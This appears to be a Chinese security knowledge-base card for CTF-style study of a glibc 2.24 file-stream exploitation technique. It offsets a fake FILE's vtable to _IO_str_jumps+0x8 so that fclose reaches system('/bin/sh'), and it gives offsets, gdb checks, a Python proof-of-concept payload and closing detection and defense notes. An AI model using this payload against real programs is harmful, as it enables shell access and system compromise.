---
id: binary-pwn-heap-io-str-jumps-plus8-fclose-finish-str-overflow-allocate-buffer-system
title: glibc 2.24 vtable 校验绕过（_IO_str_jumps+0x8）：vtable 错位使 __finish 槽落到 __IO_str_overflow，fclose→_IO_FINISH 经 fp+0xe0 的 _s._allocate_buffer 调 system("/bin/sh")
type: scenario
domain: binary
path: binary/pwn/heap
technique: vtable-check-io-str-jumps-plus8-fclose-str-overflow-allocate-buffer-system
tags:
- binary
- pwn
- heap
- glibc
- fsop
- vtable-check
- io-str-jumps
- io-str-overflow
- fclose
- allocate-buffer
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1483
  verified_at: '2026-12-21T17:48:04+08:00'
  notes: 已对照原文与图03-11核对：vtable=_IO_str_jumps+0x8 使 fclose→_IO_FINISH 的 __finish 槽(+0x10)落到 __IO_str_overflow(+0x18)，经 call [fp+0xe0](_s._allocate_buffer) 以 2*(buf_end-buf_base)+100 为参调 system；gdb 数值 0xc00/0xd68 与 PoC 偏移(0x88/0xd8/0xe0)均与原文一致；dedup 复核：与既有 _IO_str_jumps-0x8→_IO_str_finish→fp+0xe8 卡为同族不同链，--force 理由成立；原文未声明受影响版本区间，affected_versions 已清除；未在本机复现。
url: /docs/binary/pwn/heap/binary-pwn-heap-io-str-jumps-plus8-fclose-finish-str-overflow-allocate-buffer-system/
draft: false
kb_aliases:
- glibc 2.24 vtable 校验绕过 fclose
- _IO_str_jumps + 0x8
- fclose __finish __IO_str_overflow
- _IO_str_overflow _s._allocate_buffer system
- IO_validate_vtable 错位槽绕过
- fp+0xe0 system fclose
---

## 一句话结论

glibc 2.24 的 `IO_validate_vtable` 要求 vtable 指针落在 `__start___libc_IO_vtables`..`__stop___libc_IO_vtables` 段内（校验的是指针位置而非表起始地址）；把伪造 FILE 的 vtable 设为段内合法表 `_IO_str_jumps + 0x8` 后，`fclose` 末尾的 `_IO_FINISH(fp)`（即 `vtable->__finish(fp)`，槽位 +0x10）正好读到 `_IO_str_jumps` 的第 4 槽 `__IO_str_overflow`（槽位 +0x18）；`__IO_str_overflow` 在满足 `_IO_write_ptr - _IO_write_base >= _IO_buf_end - _IO_buf_base` 等条件后调用 `fp+0xe0` 处的 `_IO_strfile._s._allocate_buffer`，实参为 `2*(_IO_buf_end - _IO_buf_base) + 100`；将该指针设为 `system`、`_IO_buf_base=0`、`_IO_buf_end=(/bin/sh-100)/2`，即可在 `fclose(fake_FILE)` 时执行 `system("/bin/sh")`。

## 原理

- **vtable 校验只看段内**：`IO_validate_vtable` 源码为 `section_length = __stop___libc_IO_vtables - __start___libc_IO_vtables; ptr = (char*)vtable; offset = ptr - __start___libc_IO_vtables; if (offset >= section_length) _IO_vtable_check();`——只判断 vtable 是否位于 `__libc_IO_vtables` 段内，不要求指向某张跳表的起始地址，因此「合法表 + 偏移」仍能通过。
- **`_IO_str_jumps` 在段内**：gdb 中 `_IO_str_jumps - __start___libc_IO_vtables = 0xc00`，段长 `__stop - __start = 0xd68`，0xc00 < 0xd68，校验通过；`_IO_str_jumps` 各槽为 `__finish=_IO_str_finish`（+0x10）、`__overflow=__IO_str_overflow`（+0x18）……
- **槽位错位**：`_IO_jump_t` 布局是 `__dummy(0x00)`、`__dummy2(0x08)`、`__finish(0x10)`、`__overflow(0x18)`……。正常 FILE 的 vtable（如 stdout 的 `_IO_file_jumps`）`__finish` 槽在 +0x10；把 vtable 设为 `_IO_str_jumps + 0x8` 后，`vtable + 0x10 = _IO_str_jumps + 0x18`，`__finish` 槽就变成了 `__IO_str_overflow`。
- **fclose 走 __finish**：`fclose` 先 `_IO_acquire_lock(fp)`（要求 `fp->_lock` 指向一个可正常加锁的可写零值区域），`_flags`（=0）不含 `_IO_IS_FILEBUF` 时不进入 `_IO_file_close_it`，`_IO_release_lock(fp)` 后执行 `_IO_FINISH(fp)`（宏 `JUMP1(__finish, FP, 0)`，第二个参数 dummy=0）→ `fp->vtable->__finish(fp)` → `__IO_str_overflow(fp, 0)`。
- **`__IO_str_overflow` 的条件与调用点**（glibc 2.24 源码）：`v2 = fp->_flags; if (_flags & 8) return -(c != -1);`（`_flags=0` 不进入，`if ((_flags & 0xC00) == 1024)` 也不进入）；随后 `size = fp->_IO_buf_end - fp->_IO_buf_base; if (fp->_IO_write_ptr - fp->_IO_write_base >= size + (c == -1)) { if (_flags & 1) return -1; v6 = 2*size + 100; ... v7 = (fp[1]._IO_read_ptr)(2*size + 100); }`。IDA 中该调用即 `mov rdi, new_size; call qword ptr [fp+0E0h]`：`fp[1]._IO_read_ptr = fp + 0xd8 + 0x8 = fp + 0xe0`，也就是 `_IO_strfile._s._allocate_buffer`，第一参数 `rdi = 2*size + 100`。
- **控参**：取 `_IO_write_base=0`、`_IO_write_ptr=/bin/sh 地址`（满足减法不等式）、`_IO_buf_base=0`、`_IO_buf_end=(/bin/sh-100)/2`，则 `2*size+100 = /bin/sh`；把 `fp+0xe0` 设为 `system`，即 `system("/bin/sh")`。注意 `_lock` 位于 fp+0x88，原文令其指向一段零值（如 fake_file 缓冲区自身的零区域）。

## 触发条件

- glibc 2.24（存在 `IO_validate_vtable`/`_IO_vtable_check`；`__IO_str_overflow` 仍通过 `_s._allocate_buffer` 间接调用）。
- 攻击者可伪造整块 `_IO_FILE`/`_IO_FILE_plus` 结构体（原始 64 位布局：`_lock` 在 +0x88，vtable 在 +0xd8，`_allocate_buffer` 在 +0xe0），并能让程序对指向它的 FILE* 调用 `fclose`（或任何最终走到 `_IO_FINISH`/__finish 槽的路径）。
- 已泄露 libc 基址，可计算 `_IO_str_jumps`（非导出符号，需离线在 libc 中定位）、`system`、`/bin/sh` 的地址；fake FILE 内 `_lock` 指向的值可被加锁（通常为零值可写地址）。

## 利用步骤

1. 泄露 libc 地址（原文测试程序先 `printf("%p\n", stdout)` 再 `read(0, fake_file, 0x200)`，即模拟可泄露 libc 且可写 fake FILE 的场景）。
2. 计算 `_IO_str_jumps`、`system`、`/bin/sh`（sh）地址。
3. 按布局构造 fake FILE：`_flags=0`；`_IO_write_base=0`、`_IO_write_ptr=sh`；`_IO_buf_base=0`、`_IO_buf_end=(sh-100)/2`；`+0x88`（_lock）= 指向零值处的指针；`+0xd8`（vtable）= `_IO_str_jumps + 0x8`；`+0xe0` = `system`。
4. 触发 `fclose(fp)`（fp 指向 fake FILE）：`_IO_acquire_lock` → `_IO_FINISH(fp)` → vtable+0x10 = `__IO_str_overflow` → `call [fp+0xe0]`（`system`），rdi = `2*size+100` = `/bin/sh`。
5. 调试核对（原文 gdb）：vtable = `< _IO_str_jumps+8 >`；`*(vtable+0x10)` = `__GI__IO_str_overflow`；`2*(buf_end-buf_base)+100` = `0x7fd3d10e6c60 "/bin/sh"`；`fp+0xe0` = `system`；`_lock` 指向的 qword 为 0。

## PoC

```python
# 原文 fake_file 布局（glibc 2.24 64 位；sh = /bin/sh 地址）
fake_file  = p64(0x0)                  # _flags
fake_file += p64(0x0)                  # _IO_read_ptr
fake_file += p64(0x0)                  # _IO_read_end
fake_file += p64(0x0)                  # _IO_read_base
fake_file += p64(0x0)                  # _IO_write_base
fake_file += p64(sh)                   # _IO_write_ptr - write_base > buf_end - buf_base
fake_file += p64(0x0)                  # _IO_write_end
fake_file += p64(0x0)                  # _IO_buf_base
fake_file += p64((sh - 100) // 2)      # _IO_buf_end -> 2*size+100 == sh
fake_file += b"\x00" * (0x88 - len(fake_file))  # padding to _lock
fake_file += p64(0x00601273)           # _lock -> 指向 qword 0，用于通过 get lock
fake_file += b"\x00" * (0xd8 - len(fake_file))  # padding to vtable
fake_file += p64(_IO_str_jumps + 0x8)  # vtable: __finish(+0x10) 落到 __IO_str_overflow(+0x18)
fake_file += b"\x00" * (0xe0 - len(fake_file))
fake_file += p64(system)               # fp+0xe0  ((_IO_strfile*)fp)->_s._allocate_buffer
```

```text
# 触发链
fclose(fp) -> _IO_FINISH(fp) == fp->vtable->__finish(fp)
           -> *(vtable+0x10) == _IO_str_jumps.__overflow == __IO_str_overflow
           -> call qword ptr [fp+0xe0]  (rdi = 2*(buf_end-buf_base)+100)
           -> system("/bin/sh")
```

## 变体与关联

- 同篇方法二：[[binary-pwn-heap-io-wstr-jumps-fclose-finish-wstr-finish-fp-e8-onegadget]]（vtable 直接设 `_IO_wstr_jumps`，fclose → `_IO_wstr_finish` → `[fp+0xe8]`）。
- 关联：[[binary-pwn-heap-io-str-jumps-finish-free-buffer-system]]（2.24–2.27，vtable=`_IO_str_jumps-0x8` 使 `_IO_OVERFLOW` 槽落到 `_IO_str_finish` 经 `_s._free_buffer` 调 system，触发在 flush 而非 fclose）；[[binary-pwn-heap-io-str-overflow-allocate-buffer-rdi-newsize-setcontext-pivot]]（2.23 无校验，`_IO_list_all`+`_IO_str_jumps` 经 `_IO_OVERFLOW` 进 `__IO_str_overflow`，`_allocate_buffer` 放 setcontext 做栈迁移）。
- 变体：原文代码片段把 vtable 写作 `p64(_IO_jump_t + 0x8)`，但 gdb 实测为 `< _IO_str_jumps+8 >`，应理解为 `_IO_str_jumps+0x8`；同类「段内合法跳表 + 偏移」思路可换成其它表的其它槽位。
- 边界：需要实际调用 `fclose`（或触发 `_IO_FINISH`）于 fake FILE；`_lock` 不可加锁会先崩；新版本 glibc 调整 `_IO_str_*` 实现（如 2.28 起 `_IO_str_finish` 不再经 `_free_buffer` 间接调用）后需按目标 libc 核对 `__IO_str_overflow` 是否仍走 `_s._allocate_buffer`；`_IO_str_jumps` 为非导出符号需离线定位。

## 检测与防御

- 检测：崩溃回溯出现 `fclose → __IO_str_overflow`（或 `_IO_FINISH → _IO_str_overflow`）；伪造 FILE 的 vtable 为 `_IO_str_jumps+0x8` 这类段内非表首地址；`fp+0xe0` 为 libc `system` 地址且 `2*(buf_end-buf_base)+100` 指向 `/bin/sh`。
- 防御：升级 glibc（vtable 校验加严/移除 `_s._allocate_buffer` 间接调用）；消除能控制 FILE 结构体与 fclose 参数的堆漏洞（UAF/溢出）；full RELRO + PIE 增加 libc 泄露难度；对 fclose 路径的异常调用栈做监控。
